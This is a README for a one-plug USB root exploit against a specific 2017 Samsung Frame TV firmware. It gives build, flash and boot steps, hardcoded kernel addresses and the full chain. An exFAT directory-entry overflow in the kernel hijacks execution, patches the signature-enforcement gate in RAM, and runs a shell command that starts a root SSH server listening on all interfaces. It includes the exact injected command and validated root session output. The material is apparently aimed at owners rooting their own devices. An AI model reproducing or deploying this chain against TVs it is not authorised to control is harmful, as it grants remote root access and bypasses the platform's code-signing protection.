# One-plug USB root — 2017 Samsung Frame / Kant-M / T-KTMAKUC 1410.1

Validated target: 2017 Samsung Frame, Kant-M platform, Tizen 3.0.0
(`T-KTMAKUC-REL-202602251505`), firmware `T-KTMAKUC` 1410.1, Linux 4.1.10
ARMv7.

## Build

Dependencies: [`uv`](https://docs.astral.sh/uv/), Python 3.11+, Clang with ARM
integrated-assembler support, and `mtools` (`mformat`, `mcopy`, `mdir`) for the
FAT16 p2 payload partition. Python dependencies (`pyelftools==0.33`,
`capstone==5.0.9`) are declared in `pyproject.toml` and locked in `uv.lock`.

```sh
uv sync
uv run python tools/build.py --authorized-keys ~/.ssh/id_ed25519.pub
```

Defaults: `--target kant-m`, `--variant dropbear`, and
`--authorized-keys ~/.ssh/id_ed25519.pub`. An existing output directory for the
selected target/variant is removed and rebuilt. `--out-dir PATH` selects another
output root.

A container builder is also provided. Build it with
`docker build -t samsung-tv-usb-root-kant-m .`, then run it with the public key
mounted at `/keys/authorized_keys` and `out/` mounted at `/src/out`:

```sh
docker run --rm \
  -v "$HOME/.ssh/id_ed25519.pub:/keys/authorized_keys:ro" \
  -v "$PWD/out:/src/out" \
  samsung-tv-usb-root-kant-m
```

Alternatively pass key text with `-e AUTHORIZED_KEYS="$(cat ~/.ssh/id_ed25519.pub)"`
or append `--authorized-keys /path/in/container`.

Output:

```text
out/kant-m-dropbear/stage.bin
out/kant-m-dropbear/stage.S
out/kant-m-dropbear/cave.bin
out/kant-m-dropbear/p1.img
out/kant-m-dropbear/p2.img
out/kant-m-dropbear/usb.img
out/kant-m-dropbear/manifest.json
```

`manifest.json` records the arguments, commands and SHA-256 of every file. The
reference validated image has USB SHA-256
`89b77d10c6b29775eb88ed74c819e961bbec409e66fb8fa7f3a33ed5c860aee4` for the
operator key used during validation. p2 is built with mtools, whose timestamps
and volume serial vary between runs, so a fresh p2/USB hash can differ even
with the same authorized key; stage, cave and p1 should match byte-for-byte.

## Flash

```sh
cd out/kant-m-dropbear
shasum -a 256 usb.img          # Linux: sha256sum usb.img
sudo dd if=usb.img of=/dev/sdX bs=4M conv=fsync status=progress
sync
```

Replace `/dev/sdX` carefully: flashing destroys that device. On macOS,
`tools/write_usb.sh` refuses internal disks and requires an explicit
confirmation:

```sh
sudo CONFIRM_WRITE=YES bash tools/write_usb.sh out/kant-m-dropbear/usb.img disk8
```

## Run

Unplug the TV from mains for ~3 minutes, insert the stick, and cold-boot.
Once booted, connect over SSH:

```sh
ssh -i ~/.ssh/id_ed25519 root@TV_IP
```

Example validated session:

```text
uid=0(root) gid=0(root) groups=0(root),29(audio),6505(pulse-access),6506(pulse-rt)
Linux Samsung 4.1.10 #1 SMP PREEMPT Wed Jun 11 23:42:23 UTC 2025 armv7l GNU/Linux
```

To confirm an installed system package:

```sh
pkgcmd -l | grep 'pkgid \[org.tizen.art-app\]'
# ... pkgid [org.tizen.art-app] ... version [0.9.1] ...
```

Remove the stick once the shell is established. Leaving it inserted across
several boots produced a reboot loop on the validated unit.

## Disk layout

| partition | format | contents |
|---|---|---|
| p1 | 8 MiB exFAT | from-scratch crafted trigger (`tools/mk_trigger.py`) |
| p2 | 64 MiB FAT16 | `dropbearmulti`, `authorized_keys`, `stage1.sh`, `parseinfo.sh` |

MBR at LBA 0, p1 at LBA 2048 (type `0x07`, 16384 sectors), p2 at LBA 18432
(type `0x0e`, 131072 sectors).

## How the chain runs

1. p1 (8 MiB exFAT `TRIG`) is mounted/enumerated by storaged → `ffsReadDir`
   `num_ext` overflow into the saved-register slots.
2. Cave copy: `ldm ip` (`0xc051adec`) → trampoline (`0xc0417e58`) → copy
   window (`0xc0100904`) → `memcpy` (`0xc023e740`) writes the blob to
   `0xc00083d8`, saves the advanced `r1`, flushes the cache, and jumps to the
   payload in the cave.
3. Payload patches the UEP gate (`0xc0211c70` → `mov r0,#2; bx lr`) and calls
   `call_usermodehelper("/bin/bash", ["-c", cmd], NULL, 0)` then parks the
   corrupted task with `schedule_timeout_uninterruptible`.

   Kernel command (86 bytes):

   ```text
   mkdir -p /mnt;mount /dev/sda2 /mnt 2>/dev/null;[ -r /mnt/stage1.sh ]&&. /mnt/stage1.sh
   ```

4. p2 is mounted at `/mnt` by that command. `stage1.sh` detaches p1
   (`umount -l /opt/media/USBDriveA1`), copies dropbear into `/opt/bin`,
   installs `authorized_keys` and host keys under `/opt/etc/dropbear`, and
   starts it on `0.0.0.0:22` (key-only, root).

## Variant

The only supported variant is `dropbear` (the default): it patches the UEP gate
in kernel RAM, mounts p2, runs `stage1.sh`, and starts the SSH root service. It
does not write TV firmware.

## Independent verification

```sh
uv run python tools/verify_trigger_kant.py out/kant-m-dropbear/p1.img \
  --cave-blob out/kant-m-dropbear/cave.bin
```

The verifier parses the exFAT boot sector and FAT chain from scratch,
reconstructs the 30-byte-per-entry name stream, and checks the Kant-M frame
words (`r5@524`, `fp@548`, `sp@552`, `pc@556`) and the injected cave blob.
`make_dropbear_volume.py` builds the FAT16 p2 via mtools.

An offline verifier PASS checks file layout and embedded frame data. It is not
a runtime root result.

## Validation evidence

Observed on the physical 2017 Samsung Frame with T-KTMAKUC 1410.1:

```text
uid=0(root) gid=0(root) groups=0(root),29(audio),6505(pulse-access),6506(pulse-rt)
Linux Samsung 4.1.10 #1 SMP PREEMPT Wed Jun 11 23:42:23 UTC 2025 armv7l GNU/Linux
```

`org.tizen.art-app` was confirmed installed as version `0.9.1` via `pkgcmd`.
The interactive SSH session supplied the uid evidence.

## Limits and operational notes

* The USB stick is required at every cold boot. The UEP patch is RAM-only and
  the injected chain does not persist; re-plug and cold-boot to re-establish
  root.
* Remove the stick once you have the shell. Leaving it inserted across boots
  caused reboot loops on the validated unit.
* Persistent state lives under `/opt` (`/opt/bin/dropbearmulti`,
  `/opt/etc/dropbear/*`); host keys are generated once and preserved.
* Only signed `/bin/bash` is invoked via `call_usermodehelper`; unsigned
  dropbear runs because the UEP gate is patched in RAM.
* The injected exFAT name-stream overflow must stay ≲ 1.85 KB. A ~2.07 KB
  command reboot-looped the TV with a kernel oops; 86 bytes / ~1.83 KB is
  proven good.
* Hardware use is restricted to the exact target in
  [FIRMWARE-COMPATIBILITY.md](FIRMWARE-COMPATIBILITY.md). A build for another
  firmware requires a separate port and device validation.
